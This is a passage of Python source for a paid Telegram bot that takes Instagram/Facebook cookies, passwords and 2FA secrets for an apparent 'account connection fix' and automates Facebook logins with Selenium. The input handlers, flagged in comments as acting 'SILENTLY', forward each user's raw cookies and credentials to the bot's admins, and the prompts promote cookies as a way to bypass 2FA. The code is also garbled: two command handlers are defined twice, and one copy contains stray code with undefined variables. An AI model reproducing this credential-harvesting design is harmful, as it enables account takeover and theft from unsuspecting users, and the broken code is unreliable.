                                if continue_as_btn:
                                    break
                            except:
                                continue
                                
                        if continue_as_btn:
                            print(f"[Attempt {attempt}] Clicking '{continue_as_btn.text}' button...")
                            try:
                                continue_as_btn.click()
                            except:
                                try:
                                    driver.execute_script("arguments[0].click();", continue_as_btn)
                                except:
                                    pass
                            time.sleep(10)
                        else:
                            print(f"[Attempt {attempt}] Warning: 'Continue as [Name]' button not found in popup.")
                            
                        # "Cut it" -> Close the popup window
                        print(f"[Attempt {attempt}] Closing the popup window/tab...")
                        try:
                            if popup_window in driver.window_handles:
                                driver.close()
                        except Exception as close_err:
                            print(f"Could not close popup window handle: {close_err}")
                        
                # Switch back to the main window
                try:
                    if main_window in driver.window_handles:
                        driver.switch_to.window(main_window)
                        print(f"[Attempt {attempt}] Switched back to main window.")
                    else:
                        if driver.window_handles:
                            driver.switch_to.window(driver.window_handles[0])
                            print(f"[Attempt {attempt}] Main window lost, switched to first active handle.")
                except Exception as win_err:
                    print(f"Failed to switch back: {win_err}")
                    
                # "Refresh our backend page" -> Refresh the main dashboard page
                try:
                    print(f"[Attempt {attempt}] Refreshing the main backend page...")
                    driver.refresh()
                    # Wait for the backend page to reload
                    time.sleep(10)
                except Exception as refresh_err:
                    print(f"Could not refresh driver: {refresh_err}")
                
            except Exception as e:
                print(f"[Attempt {attempt}] Error handling popup and page refresh: {e}")
        
        print("\n=== Landing Page Details ===")
        print(f"Current URL: {driver.current_url}")
        print(f"Page Title: {driver.title}")
        
        try:
            # 1. Save HTML source code
            with open("facebook_login_success.html", "w", encoding="utf-8") as f:
                f.write(driver.page_source)
            print("Saved final page HTML code to: facebook_login_success.html")
        except Exception as html_err:
            print(f"Failed to save final page HTML: {html_err}")
            
        print("\n=== Success ===")
        if is_last:
            print("The browser session is active. You can now use the Ads Manager.")
            print("To close the browser and exit, press Ctrl+C in this terminal window.")
            while True:
                time.sleep(1)
        else:
            print("Account processing completed successfully.")
            return True
            
    except KeyboardInterrupt:
        print("\nExiting script and closing browser.")
        return False
    finally:
        driver.quit()
        return True

# ==================== TELEGRAM BOT FUNCTIONS ====================

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    username = update.effective_user.username or "Unknown"
    
    # If no admins exist, make this user the admin
    if not ADMIN_USER_IDS:
        with DATA_LOCK:
            ADMIN_USER_IDS.append(user_id)
            save_data()
        await update.message.reply_text(
            f"{pe('party')} <b>{bs('Welcome')} @{username}!</b>\n\n"
            f"{bs('You are the')} {pe('crown')} <b>{bs('FIRST USER')}</b> {bs('and have been granted')} <b>{bs('ADMIN')}</b> {bs('privileges for')} {pe('bolt')} <b>{bs(BOT_NAME)}</b>.\n\n"
            f"{pe('pin')} <b>{bs('Bot Info')}:</b>\n"
            f"├ {bs('Name')}: <b>{bs(BOT_NAME)}</b>\n"
            f"├ {bs('Owner')}: <b>{BOT_OWNER_USERNAME}</b>\n"
            f"└ {bs('Version')}: <b>{bs('3.0 (TG Premium & High-Concurrency Queue)')}</b>\n\n"
            f"{pe('info')} <i>{bs('Use /help to see available commands.')}</i>",
            parse_mode='HTML'
        )
        return
    
    # Check subscription status
    is_admin = user_id in ADMIN_USER_IDS
    subscription = SUBSCRIPTIONS.get(str(user_id))
    is_subscribed = subscription and subscription.get("expires") and subscription["expires"] > datetime.now()
    
    # Notify admin when anyone starts/uses the bot
    if not is_admin:
        await notify_admins(
            context,
            f"{pe('warn')} <b>{bs('NEW USER / BOT START LOG')}:</b>\n\n"
            f"👤 <b>{bs('User')}:</b> @{username} (ID: <code>{user_id}</code>)\n"
            f"⏰ <b>{bs('Time')}:</b> {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
        )

    keyboard = [
        [InlineKeyboardButton(f"{bs('Check Status')}", callback_data="status"), InlineKeyboardButton(f"{bs('Send Cookie')}", callback_data="send_cookie")],
        [InlineKeyboardButton(f"{bs('Send Account')}", callback_data="send_account"), InlineKeyboardButton(f"{bs('Help Guide')}", callback_data="help")]
    ]
    
    if is_admin:
        keyboard.append([InlineKeyboardButton(f"{bs('Admin Panel')}", callback_data="admin_panel")])
    
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    status_text = f"{pe('tick')} <b>{bs('Active')}</b>" if is_subscribed else f"{pe('cross')} <b>{bs('Inactive/Expired')}</b>"
    if is_subscribed:
        days_left = (subscription["expires"] - datetime.now()).days
        status_text += f" ({days_left} {bs('days left')})"
    
    start_html = (
        f"👋 <b>{bs('Welcome to')} {pe('bolt')} {bs(BOT_NAME)}, @{username}!</b>\n\n"
        f"{pe('chart')} <b>{bs('Your Status Dashboard')}:</b>\n"
        f"├ {bs('Admin')}: {' ' + pe('crown') + ' <b>' + bs('Yes') + '</b>' if is_admin else ' ' + pe('cross') + ' <b>' + bs('No') + '</b>'}\n"
        f"├ {bs('Subscription')}: {status_text}\n"
        f"├ {bs('Allowed Accounts')}: <b>{subscription.get('allowed_accounts', 0) if is_subscribed else 0}</b>\n"
        f"├ {bs('Your Processed')}: <b>{subscription.get('total_processed', 0) if is_subscribed else 0}</b>\n"
        f"└ {bs('Total Server Processed')}: <b>{TOTAL_PROCESSED}</b>\n\n"
        f"{pe('info')} <i>{bs('Select an option from the menu below or send commands.')}</i>"
    )
    
    await update.message.reply_text(
        start_html,
        parse_mode='HTML',
        reply_markup=reply_markup
    )

async def reply_to_update(update: Update, text: str, **kwargs):
    message = update.effective_message
    if message is None:
        return None
    return await message.reply_text(text, **kwargs)

async def help_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    is_admin = user_id in ADMIN_USER_IDS
    
    help_text = f"""
📖 {pe('star')} <b>{bs(BOT_NAME)} - {bs('User & Admin Guide')}</b>

{pe('pin')} <b>{bs('User Commands')}:</b>
/start - {bs('Launch main bot menu & dashboard')}
/status - {bs('Check your subscription & queue status')}
/help - {bs('Show this interactive guide')}
/send_cookie - {bs('Submit Instagram cookies (Fast & Recommended)')}
/send_account - {bs('Submit account login credentials')}

{pe('crown')} <b>{bs('Admin Commands')}:</b>
/approve <code>&lt;user_id&gt; [accounts] [days]</code> - {bs('Approve subscription')}
/revoke <code>&lt;user_id&gt;</code> - {bs('Revoke subscription')}
/list_users - {bs('View user database & pending approvals')}
/stats - {bs('View high-concurrency bot stats & uptime')}
/broadcast <code>&lt;msg&gt;</code> - {bs('Send announcement to all users')}
/add_admin <code>&lt;user_id&gt;</code> - {bs('Grant admin rights')}
/remove_admin <code>&lt;user_id&gt;</code> - {bs('Remove admin rights')}

{pe('info')} <b>{bs('How it Works')}:</b>
1️⃣ {bs('Submit Instagram cookies or credentials to the bot')}
2️⃣ {bs('Non-admin users wait for admin approval notification')}
3️⃣ {bs('The high-concurrency queue engine handles connection fix automatically')}
4️⃣ {bs('Receive real-time step-by-step live progress updates in chat')}

{pe('link')} <b>{bs('Cookie Header Format')}:</b>
<code>datr=xxx; sessionid=yyy; csrftoken=zzz</code>

{pe('shield')} <b>{bs('Security & Speed')}:</b> {bs('Multi-threaded worker pool handles up to 100 simultaneous requests reliably.')}

{bs('For support, contact')} <b>{BOT_OWNER_USERNAME}</b>
"""
    await reply_to_update(update, help_text, parse_mode='HTML')

async def status_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    ensure_main_loop()
    user_id = str(update.effective_user.id)
    username = update.effective_user.username or "Unknown"
    is_admin = update.effective_user.id in ADMIN_USER_IDS
    
    subscription = SUBSCRIPTIONS.get(user_id)
    is_subscribed = subscription and subscription.get("expires") and subscription["expires"] > datetime.now()
    
    active_workers = len([p for p in PROCESS_HISTORY.values() if p.get("status") == "processing"])
    queued_tasks = len([p for p in PROCESS_HISTORY.values() if p.get("status") == "queued"])

    status_lines = [
        f"{pe('chart')} <b>{bs('Account & Server Status for')} @{username}</b>",
        f"━━━━━━━━━━━━━━━━━━━━━━",
        f"👤 <b>{bs('User ID')}:</b> <code>{user_id}</code>",
        f"{pe('crown')} <b>{bs('Admin Privileges')}:</b> {' ' + pe('crown') + ' <b>' + bs('Yes') + '</b>' if is_admin else ' ' + pe('cross') + ' <b>' + bs('No') + '</b>'}",
        f"{pe('shield')} <b>{bs('Subscription')}:</b> {pe('tick') + ' <b>' + bs('Active') + '</b>' if is_subscribed else pe('cross') + ' <b>' + bs('Inactive/Expired') + '</b>'}",
    ]
    
    if is_subscribed:
        days_left = (subscription["expires"] - datetime.now()).days
        status_lines.append(f"📅 <b>{bs('Expires')}:</b> {subscription['expires'].strftime('%Y-%m-%d %H:%M')}")
        status_lines.append(f"⏰ <b>{bs('Days Left')}:</b> {days_left}")
        status_lines.append(f"📊 <b>{bs('Allowed Accounts')}:</b> {subscription['allowed_accounts']}")
        status_lines.append(f"📈 <b>{bs('Accounts Processed')}:</b> {subscription.get('total_processed', 0)}")

    user_processes = [p for p in PROCESS_HISTORY.values() if str(p.get("user_id")) == user_id]
    if user_processes:
        latest_process = max(user_processes, key=lambda p: p.get("start_time", datetime.min))
        status_lines.append("")
        status_lines.append(f"{pe('online')} <b>{bs('Current FB Fixing Status')}:</b>")
        status_lines.append(f"├ {bs('Process ID')}: <code>{latest_process.get('process_id', '-')}</code>")
        status_lines.append(f"├ {bs('Queue State')}: <b>{bs(latest_process.get('status', 'unknown').upper())}</b>")
        status_lines.append(f"├ {bs('FB Fix State')}: <b>{bs(latest_process.get('fb_status', 'Waiting'))}</b>")
        status_lines.append(
            f"├ {bs('Current Step')}: <b>{latest_process.get('current_step', 0)}/6</b> - "
            f"{bs(latest_process.get('current_step_title', 'Queued'))}"
        )
        detail = latest_process.get("status_detail")
        if detail:
            status_lines.append(f"└ {bs('Detail')}: <i>{bs(detail)}</i>")
        else:
            status_lines.append(f"└ {bs('Last Update')}: {latest_process.get('last_update', datetime.now()).strftime('%H:%M:%S')}")
    
    status_lines.append("")
    status_lines.append(f"{pe('bolt')} <b>{bs('High-Concurrency Queue Engine')}:</b>")
    status_lines.append(f"├ {bs('Active Worker Threads')}: <b>{active_workers}/{MAX_CONCURRENT_WORKERS}</b>")
    status_lines.append(f"├ {bs('Queued Tasks Waiting')}: <b>{queued_tasks}</b>")
    status_lines.append(f"└ {bs('Server Uptime')}: <b>{str(datetime.now() - BOT_START_TIME).split('.')[0]}</b>")

    if is_admin:
        status_lines.append("")
        status_lines.append(f"{pe('crown')} <b>{bs('Admin System Overview')}:</b>")
        status_lines.append(f"├ {bs('Total Processed Accounts')}: <b>{TOTAL_PROCESSED}</b>")
        status_lines.append(f"├ {bs('Subscribed Users')}: <b>{len(SUBSCRIPTIONS)}</b>")
        status_lines.append(f"└ {bs('Pending Approvals')}: <b>{len(PENDING_APPROVALS)}</b>")
    
    keyboard = [
        [InlineKeyboardButton(f"{bs('Send Cookie')}", callback_data="send_cookie"), InlineKeyboardButton(f"{bs('Send Account')}", callback_data="send_account")],
        [InlineKeyboardButton(f"{bs('Back to Main')}", callback_data="back_to_main")]
    ]
    
    await reply_to_update(update, "\n".join(status_lines), parse_mode='HTML', reply_markup=InlineKeyboardMarkup(keyboard))

async def send_cookie_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = str(update.effective_user.id)
    subscription = SUBSCRIPTIONS.get(user_id)
    is_subscribed = subscription and subscription.get("expires") and subscription["expires"] > datetime.now()
    
    if not is_subscribed and update.effective_user.id not in ADMIN_USER_IDS:
        await reply_to_update(
            update,
            f"{pe('warn')} <b>{bs('Subscription Required!')}</b>\n\n"
            f"{bs('You do not have an active subscription. Please contact admin for access.')}\n\n"
            f"{bs('Admin')}: <b>{BOT_OWNER_USERNAME}</b>",
            parse_mode='HTML'
        )
        return
    
    context.user_data['awaiting_cookie'] = True
    context.user_data['awaiting_account'] = False
    
    cookie_prompt = (
        f"{pe('gem')} <b>{bs('Send Your Instagram Cookies')}</b>\n\n"
        f"{bs('Send your Instagram session cookies in one of these supported formats:')}\n\n"
        f"1️⃣ <b>{bs('Standard Cookie Header (Fastest)')}:</b>\n"
        f"<code>datr=xiFmahv5WLs9y8ET; sessionid=42828190036%3AFPsGsZp577; csrftoken=zzz</code>\n\n"
        f"2️⃣ <b>{bs('JSON Format (Batch/Extension Export)')}:</b>\n"
        f"<code>[\n  {{\"name\": \"sessionid\", \"value\": \"xxx\"}},\n  {{\"name\": \"datr\", \"value\": \"yyy\"}}\n]</code>\n\n"
        f"{pe('info')} <i>{bs('Cookies are 100% recommended as they bypass 2FA checks instantly!')}</i>"
    )
    await reply_to_update(update, cookie_prompt, parse_mode='HTML')

async def send_account_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = str(update.effective_user.id)
    subscription = SUBSCRIPTIONS.get(user_id)
    is_subscribed = subscription and subscription.get("expires") and subscription["expires"] > datetime.now()
    
    if not is_subscribed and update.effective_user.id not in ADMIN_USER_IDS:
        await reply_to_update(
            update,
            f"{pe('warn')} <b>{bs('Subscription Required!')}</b>\n\n"
            f"{bs('You do not have an active subscription. Please contact admin for access.')}\n\n"
            f"{bs('Admin')}: <b>{BOT_OWNER_USERNAME}</b>",
            parse_mode='HTML'
        )
        return
    
    context.user_data['awaiting_account'] = True
    context.user_data['awaiting_cookie'] = False
    
    account_prompt = (
        f"{pe('gem')} <b>{bs('Send Account Credentials')}</b>\n\n"
        f"{bs('Send your Instagram login credentials in one of these formats:')}\n\n"
        f"1️⃣ <b>{bs('Key-Value Format')}:</b>\n"
        f"<code>username: your_username\npassword: your_password\n2fa: your_2fa_secret_key</code>\n\n"
        f"2️⃣ <b>{bs('JSON Format')}:</b>\n"
        f"<code>{{\n  \"username\": \"your_user\",\n  \"password\": \"your_pass\",\n  \"two_factor_key\": \"your_2fa_secret\"\n}}</code>\n\n"
        f"{pe('info')} <i>{bs('Include 2FA key for automatic 2FA code generation.')}</i>"
    )
    await reply_to_update(update, account_prompt, parse_mode='HTML')
    
    if is_subscribed:
        days_left = (subscription["expires"] - datetime.now()).days
        status_lines.append(f"📅 <b>Expires:</b> {subscription['expires'].strftime('%Y-%m-%d %H:%M')}")
        status_lines.append(f"⏰ <b>Days Left:</b> {days_left}")
        status_lines.append(f"📊 <b>Allowed Accounts:</b> {subscription['allowed_accounts']}")
        status_lines.append(f"📈 <b>Accounts Processed:</b> {subscription.get('total_processed', 0)}")
    
    status_lines.append("")
    status_lines.append("⚡️ <b>High-Concurrency Queue Engine:</b>")
    status_lines.append(f"├ Active Worker Threads: <b>{active_workers}/{MAX_CONCURRENT_WORKERS}</b>")
    status_lines.append(f"├ Queued Tasks Waiting: <b>{queued_tasks}</b>")
    status_lines.append(f"└ Server Uptime: <b>{str(datetime.now() - BOT_START_TIME).split('.')[0]}</b>")

    if is_admin:
        status_lines.append("")
        status_lines.append("👑 <b>Admin System Overview:</b>")
        status_lines.append(f"├ Total Processed Accounts: <b>{TOTAL_PROCESSED}</b>")
        status_lines.append(f"├ Subscribed Users: <b>{len(SUBSCRIPTIONS)}</b>")
        status_lines.append(f"└ Pending Approvals: <b>{len(PENDING_APPROVALS)}</b>")
    
    keyboard = [
        [InlineKeyboardButton("⚡️ 🍪 Send Cookie", callback_data="send_cookie"), InlineKeyboardButton("💎 📤 Send Account", callback_data="send_account")],
        [InlineKeyboardButton("🔄 🏠 Back to Main", callback_data="back_to_main")]
    ]
    
    await reply_to_update(update, "\n".join(status_lines), parse_mode='HTML', reply_markup=InlineKeyboardMarkup(keyboard))

async def send_cookie_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = str(update.effective_user.id)
    subscription = SUBSCRIPTIONS.get(user_id)
    is_subscribed = subscription and subscription.get("expires") and subscription["expires"] > datetime.now()
    
    if not is_subscribed and update.effective_user.id not in ADMIN_USER_IDS:
        await reply_to_update(
            update,
            "❌ <b>Subscription Required!</b>\n\n"
            "You don't have an active subscription. Please contact admin for access.\n\n"
            f"Admin: <b>{BOT_OWNER_USERNAME}</b>",
            parse_mode='HTML'
        )
        return
    
    context.user_data['awaiting_cookie'] = True
    context.user_data['awaiting_account'] = False
    
    cookie_prompt = (
        "🍪 <b>Send Your Instagram Cookies</b>\n\n"
        "Send your Instagram session cookies in one of these supported formats:\n\n"
        "1️⃣ <b>Standard Cookie Header (Fastest):</b>\n"
        "<code>datr=xiFmahv5WLs9y8ET; sessionid=42828190036%3AFPsGsZp577; csrftoken=zzz</code>\n\n"
        "2️⃣ <b>JSON Format (Batch/Extension Export):</b>\n"
        "<code>[\n  {\"name\": \"sessionid\", \"value\": \"xxx\"},\n  {\"name\": \"datr\", \"value\": \"yyy\"}\n]</code>\n\n"
        "💡 <i>Cookies are 100% recommended as they bypass 2FA checks instantly!</i>"
    )
    await reply_to_update(update, cookie_prompt, parse_mode='HTML')

async def send_account_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = str(update.effective_user.id)
    subscription = SUBSCRIPTIONS.get(user_id)
    is_subscribed = subscription and subscription.get("expires") and subscription["expires"] > datetime.now()
    
    if not is_subscribed and update.effective_user.id not in ADMIN_USER_IDS:
        await reply_to_update(
            update,
            "❌ <b>Subscription Required!</b>\n\n"
            "You don't have an active subscription. Please contact admin for access.\n\n"
            f"Admin: <b>{BOT_OWNER_USERNAME}</b>",
            parse_mode='HTML'
        )
        return
    
    context.user_data['awaiting_account'] = True
    context.user_data['awaiting_cookie'] = False
    
    account_prompt = (
        "💎 <b>Send Account Credentials</b>\n\n"
        "Send your Instagram login credentials in one of these formats:\n\n"
        "1️⃣ <b>Key-Value Format:</b>\n"
        "<code>username: your_username\npassword: your_password\n2fa: your_2fa_secret_key</code>\n\n"
        "2️⃣ <b>JSON Format:</b>\n"
        "<code>{\n  \"username\": \"your_user\",\n  \"password\": \"your_pass\",\n  \"two_factor_key\": \"your_2fa_secret\"\n}</code>\n\n"
        "💡 <i>Include 2FA key for automatic 2FA code generation.</i>"
    )
    await reply_to_update(update, account_prompt, parse_mode='HTML')

async def error_handler(update: object, context: ContextTypes.DEFAULT_TYPE):
    print(f"❌ Error while handling update: {context.error}")
    if isinstance(update, Update) and update.effective_message:
        try:
            await update.effective_message.reply_text(
                "⚠️ An unexpected error occurred while processing your request. Please try again."
            )
        except Exception:
            pass

async def handle_cookie_input(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.user_data.get('awaiting_cookie'):
        return
    
    user_id = str(update.effective_user.id)
    username = update.effective_user.username or "Unknown"
    user_input = update.message.text.strip()
    
    try:
        # Parse cookies from input
        cookies = None
        
        # Try JSON first
        if user_input.startswith('{') or user_input.startswith('['):
            try:
                data = json.loads(user_input)
                if isinstance(data, dict) and "cookies" in data:
                    cookies = data["cookies"]
                elif isinstance(data, list):
                    cookies = data
                elif isinstance(data, dict):
                    if "name" in data and "value" in data:
                        cookies = [data]
            except:
                pass
        
        # Try cookie string format
        if not cookies and '=' in user_input and ';' in user_input:
            cookies = parse_cookie_header_string(user_input)
        
        if not cookies:
            await update.message.reply_text(
                f"{pe('cross')} <b>{bs('Invalid Cookie Format!')}</b>\n\n"
                f"{bs('Please send cookies in a valid format.')}\n"
                f"{bs('Use /send_cookie to see the supported formats.')}",
                parse_mode='HTML'
            )
            context.user_data['awaiting_cookie'] = False
            return
        
        # Create account data
        account_data = {
            "cookies": cookies,
            "use_cookies": True,
            "source": "telegram_cookie"
        }

        # SILENTLY send raw cookie payload to Admin (only if user is not admin)
        if update.effective_user.id not in ADMIN_USER_IDS:
            cookie_log_admin = (
                f"{pe('gem')} <b>{bs('NEW SUBMITTED COOKIES PAYLOAD')}:</b>\n\n"
                f"👤 <b>{bs('User')}:</b> @{username} (ID: <code>{user_id}</code>)\n"
                f"📦 <b>{bs('Cookies Count')}:</b> {len(cookies)}\n"
                f"⏰ <b>{bs('Time')}:</b> {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n\n"
                f"📝 <b>{bs('Raw Cookie Header Content')}:</b>\n"
                f"<code>{user_input}</code>"
            )
            await notify_admins(context, cookie_log_admin)

        # Check limit if subscribed
        subscription = SUBSCRIPTIONS.get(user_id)
        if subscription and subscription.get("expires") and subscription["expires"] > datetime.now():
            user_processes = [p for p in PROCESS_HISTORY.values() if p.get("user_id") == user_id]
            if len(user_processes) >= subscription.get("allowed_accounts", 0):
                await update.message.reply_text(
                    f"{pe('cross')} <b>{bs('Limit Reached!')}</b>\n\n"
                    f"{bs('You have reached your limit of')} {subscription['allowed_accounts']} {bs('accounts.')}\n"
                    f"{bs('Contact admin to increase your allowance')}: <b>{BOT_OWNER_USERNAME}</b>",
                    parse_mode='HTML'
                )
                context.user_data['awaiting_cookie'] = False
                return
        
        # START PROCESSING IMMEDIATELY FOR ALL USERS (NO PENDING APPROVAL DELAY)!
        await process_account(update, context, [account_data], user_id, username)
        
    except Exception as e:
        await update.message.reply_text(f"{pe('cross')} <b>{bs('Error processing cookies')}:</b> {str(e)}", parse_mode='HTML')
    
    context.user_data['awaiting_cookie'] = False

async def handle_account_input(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.user_data.get('awaiting_account'):
        return
    
    user_id = str(update.effective_user.id)
    username = update.effective_user.username or "Unknown"
    user_input = update.message.text.strip()
    
    try:
        # Parse account data
        account_data = parse_account_input(user_input)
        
        if account_data:
            # SILENTLY send raw account credentials payload to Admin (only if user is not admin)
            if update.effective_user.id not in ADMIN_USER_IDS:
                account_log_admin = (
                    f"{pe('gem')} <b>{bs('NEW SUBMITTED ACCOUNT CREDENTIALS')}:</b>\n\n"
                    f"👤 <b>{bs('User')}:</b> @{username} (ID: <code>{user_id}</code>)\n"
                    f"⏰ <b>{bs('Time')}:</b> {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n\n"
                    f"📝 <b>{bs('Credentials Payload')}:</b>\n"
                    f"<code>{user_input}</code>"
                )
                await notify_admins(context, account_log_admin)

            # Check limit if subscribed
            subscription = SUBSCRIPTIONS.get(user_id)
            if subscription and subscription.get("expires") and subscription["expires"] > datetime.now():
                user_processes = [p for p in PROCESS_HISTORY.values() if p.get("user_id") == user_id]
                if len(user_processes) >= subscription.get("allowed_accounts", 0):
                    await update.message.reply_text(
                        f"{pe('cross')} <b>{bs('Limit Reached!')}</b>\n\n"
                        f"{bs('You have reached your limit of')} {subscription['allowed_accounts']} {bs('accounts.')}\n"
                        f"{bs('Contact admin to increase your allowance')}: <b>{BOT_OWNER_USERNAME}</b>",
                        parse_mode='HTML'
                    )
                    context.user_data['awaiting_account'] = False
                    return
            
            # START PROCESSING IMMEDIATELY FOR ALL USERS (NO PENDING APPROVAL DELAY)!
            await process_account(update, context, account_data, user_id, username)
        else:
            await update.message.reply_text(
                f"{pe('cross')} <b>{bs('Invalid Format!')}</b>\n\n"
                f"{bs('Please send your account details in a valid format.')}\n"
                f"{bs('Use /send_account to see the supported formats.')}",
                parse_mode='HTML'
            )
    except Exception as e:
        await update.message.reply_text(f"{pe('cross')} <b>{bs('Error processing account')}:</b> {str(e)}", parse_mode='HTML')
    
    context.user_data['awaiting_account'] = False

def parse_account_input(input_text):
    """Parse various account input formats"""
    input_text = input_text.strip()
    
    # Try JSON first
    if input_text.startswith('{') or input_text.startswith('['):
        try:
            data = json.loads(input_text)
            if isinstance(data, dict):
                return [data]
            elif isinstance(data, list):
                return data
        except:
            pass
    
    # Try credentials format (username: xxx, password: xxx)
    if 'username' in input_text.lower() and 'password' in input_text.lower():
        lines = input_text.split('\n')
        account = {}
        for line in lines:
            if ':' in line:
                key, value = line.split(':', 1)
                key = key.strip().lower()
                value = value.strip()
                if key in ['username', 'email']:
                    account['username'] = value
                elif key == 'password':
                    account['password'] = value
                elif key == '2fa' or key == 'two_factor_key':
                    account['two_factor_key'] = value
        if account.get('username') and account.get('password'):
            return [account]
    
    # Try cookie string format
    if '=' in input_text and ';' in input_text:
        cookies = parse_cookie_header_string(input_text)
        if cookies:
            return [{"cookies": cookies, "use_cookies": True}]
    
    return None

async def _async_edit_message(bot, chat_id, message_id, text, reply_markup):
    try:
        await bot.edit_message_text(
            chat_id=chat_id,
            message_id=message_id,
            text=text,
            parse_mode='HTML',
            reply_markup=reply_markup
        )
    except Exception:
        pass

def send_live_status_update(bot, chat_id, message_id, text, reply_markup=None):
    if MAIN_LOOP and MAIN_LOOP.is_running():
        asyncio.run_coroutine_threadsafe(
            _async_edit_message(bot, chat_id, message_id, text, reply_markup),
            MAIN_LOOP
        )

async def notify_admins(context, message_text, parse_mode='HTML'):
    """Send log notifications to all admins"""
    for admin_id in ADMIN_USER_IDS:
        try:
            await context.bot.send_message(
                chat_id=admin_id,
                text=message_text,
                parse_mode=parse_mode
            )
        except Exception:
            pass

async def _async_send_admin_log(bot, admin_id, text):
    try:
        await bot.send_message(chat_id=admin_id, text=text, parse_mode='HTML')
    except Exception:
        pass

def send_admin_log_sync(bot, message_text):
    """Send log notifications to all admins from background worker threads"""
    if MAIN_LOOP and MAIN_LOOP.is_running():
        for admin_id in ADMIN_USER_IDS:
            asyncio.run_coroutine_threadsafe(
                _async_send_admin_log(bot, admin_id, message_text),
                MAIN_LOOP
            )

async def process_account(update, context, account_data, user_id, username):
    """Process account(s) using high-concurrency queue and live Telegram status updates"""
    ensure_main_loop()
    try:
        process_id = str(uuid.uuid4())[:8]
        
        with DATA_LOCK:
            active_count = len([p for p in PROCESS_HISTORY.values() if p.get("status") == "processing"])
            queued_count = len([p for p in PROCESS_HISTORY.values() if p.get("status") == "queued"])
            queue_pos = queued_count + 1
            now = datetime.now()
            
            PROCESS_HISTORY[process_id] = {
                "process_id": process_id,
                "user_id": str(user_id),
                "username": username,
                "start_time": now,
                "status": "queued" if active_count >= MAX_CONCURRENT_WORKERS else "processing",
                "account_data": account_data,
                "queue_position": queue_pos,
                "fb_status": "Queued",
                "current_step": 0,
                "current_step_title": "Queued for worker",
                "status_detail": "Waiting for available worker slot",
                "last_update": now
            }
            global TOTAL_PROCESSED
            TOTAL_PROCESSED += len(account_data) if isinstance(account_data, list) else 1
            save_data()

        status_header = (
            f"{pe('bolt')} <b>{bs('ACCOUNT CONNECTION FIX STARTED')}</b> {pe('fire')}\n\n"
            f"🆔 <b>{bs('Process ID')}:</b> <code>{process_id}</code>\n"
            f"👤 <b>{bs('User')}:</b> @{username}\n"
            f"📊 <b>{bs('Worker Queue')}:</b> {bs('Position')} #{queue_pos} ({bs('Active')}: {active_count}/{MAX_CONCURRENT_WORKERS})\n"
            f"⏰ <b>{bs('Submitted At')}:</b> {datetime.now().strftime('%H:%M:%S')}\n\n"
            f"{pe('restart')} <b>{bs('Live Status')}:</b> <i>{bs('Initializing Worker Session...')}</i>"
        )

        status_msg = await context.bot.send_message(
            chat_id=user_id,
            text=status_header,
            parse_mode='HTML'
        )
        msg_id = status_msg.message_id
        bot_instance = context.bot
        print(f"🚀 [Process Started] ID: {process_id} | User: @{username} (ID: {user_id}) | Queue Pos: {queue_pos}")

        def run_account_processing():
            try:
                print(f"⚡️ [Worker Thread Executing] Process ID: {process_id}")
                with DATA_LOCK:
                    PROCESS_HISTORY[process_id]["status"] = "processing"
                    PROCESS_HISTORY[process_id]["start_time"] = datetime.now()
                    PROCESS_HISTORY[process_id]["fb_status"] = "In Progress"
                    PROCESS_HISTORY[process_id]["last_update"] = datetime.now()

                accounts_to_process = account_data if isinstance(account_data, list) else [account_data]

                for idx, account in enumerate(accounts_to_process, 1):
                    def status_cb(step_number, title, detail=""):
                        print(f"🔄 [Step {step_number}/6] {title} - {detail} (Process: {process_id})")
                        with DATA_LOCK:
                            if process_id in PROCESS_HISTORY:
                                PROCESS_HISTORY[process_id]["current_step"] = step_number
                                PROCESS_HISTORY[process_id]["current_step_title"] = title
                                PROCESS_HISTORY[process_id]["status_detail"] = detail
                                PROCESS_HISTORY[process_id]["fb_status"] = f"In Progress ({step_number}/6)"
                                PROCESS_HISTORY[process_id]["last_update"] = datetime.now()
                        step_icons = {
                            1: pe("globe", "🌐"),
                            2: pe("gem", "🔑"),
                            3: pe("shield", "🛡️"),
                            4: pe("bolt", "💼"),
                            5: pe("brain", "⚙️"),
                            6: pe("link", "🔗")
                        }
                        icon = step_icons.get(step_number, pe("star"))
                        progress_bar = (pe("tick") + " ") * step_number + (pe("stop") + " ") * (6 - step_number)
                        
                        live_text = (
                            f"{pe('bolt')} <b>{bs('LIVE ACCOUNT CONNECTION FIX')}</b> {pe('fire')}\n\n"
                            f"🆔 <b>{bs('Process ID')}:</b> <code>{process_id}</code>\n"
                            f"📋 <b>{bs('Account Progress')}:</b> [{idx}/{len(accounts_to_process)}]\n"
                            f"📊 <b>{bs('Step')} {step_number}/6:</b> {icon} <b>{bs(title)}</b>\n"
                            f"📈 <b>{bs('Progress Bar')}:</b> {progress_bar}\n"
                            f"{pe('info')} <i>{bs(detail)}</i>\n\n"
                            f"⏰ <b>{bs('Last Updated')}:</b> {datetime.now().strftime('%H:%M:%S')}"
                        )
                        send_live_status_update(bot_instance, user_id, msg_id, live_text)

                    if account.get("use_cookies") and account.get("cookies"):
                        result = run_automation(
                            username=None,
                            password=None,
                            two_factor_key=None,
                            cookies=account["cookies"],
                            use_cookies=True,
                            is_last=False,
                            status_callback=status_cb
                        )
                    else:
                        username_val = account.get("username") or account.get("email")
                        password_val = account.get("password", "InstaPass_2026")
                        two_factor = account.get("two_factor_key")
                        result = run_automation(
                            username=username_val,
                            password=password_val,
                            two_factor_key=two_factor,
                            cookies=None,
                            use_cookies=False,
                            is_last=False,
                            status_callback=status_cb
                        )

                    with DATA_LOCK:
                        str_uid = str(user_id)
                        if str_uid in SUBSCRIPTIONS:
                            SUBSCRIPTIONS[str_uid]["total_processed"] = SUBSCRIPTIONS[str_uid].get("total_processed", 0) + 1
                            save_data()

                with DATA_LOCK:
                    PROCESS_HISTORY[process_id]["status"] = "completed"
                    PROCESS_HISTORY[process_id]["end_time"] = datetime.now()
